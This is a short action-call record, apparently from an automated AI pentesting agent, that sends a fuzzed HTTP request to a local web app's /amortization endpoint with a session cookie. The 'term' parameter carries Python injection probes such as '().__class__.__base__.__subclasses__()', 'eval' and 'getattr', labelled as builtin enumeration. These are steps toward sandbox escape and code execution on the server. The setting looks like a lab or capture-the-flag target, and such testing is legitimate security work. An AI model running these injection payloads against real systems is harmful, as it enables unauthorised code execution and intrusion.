# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":100,"max-requests":8,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["int(%271%27)","chr(65)","bytes([65])","getattr","().__class__.__base__.__subclasses__().__len__()","().__class__.__name__.__len__()","help","eval"]}},"identifier":"builtin_enum_probe"}
```

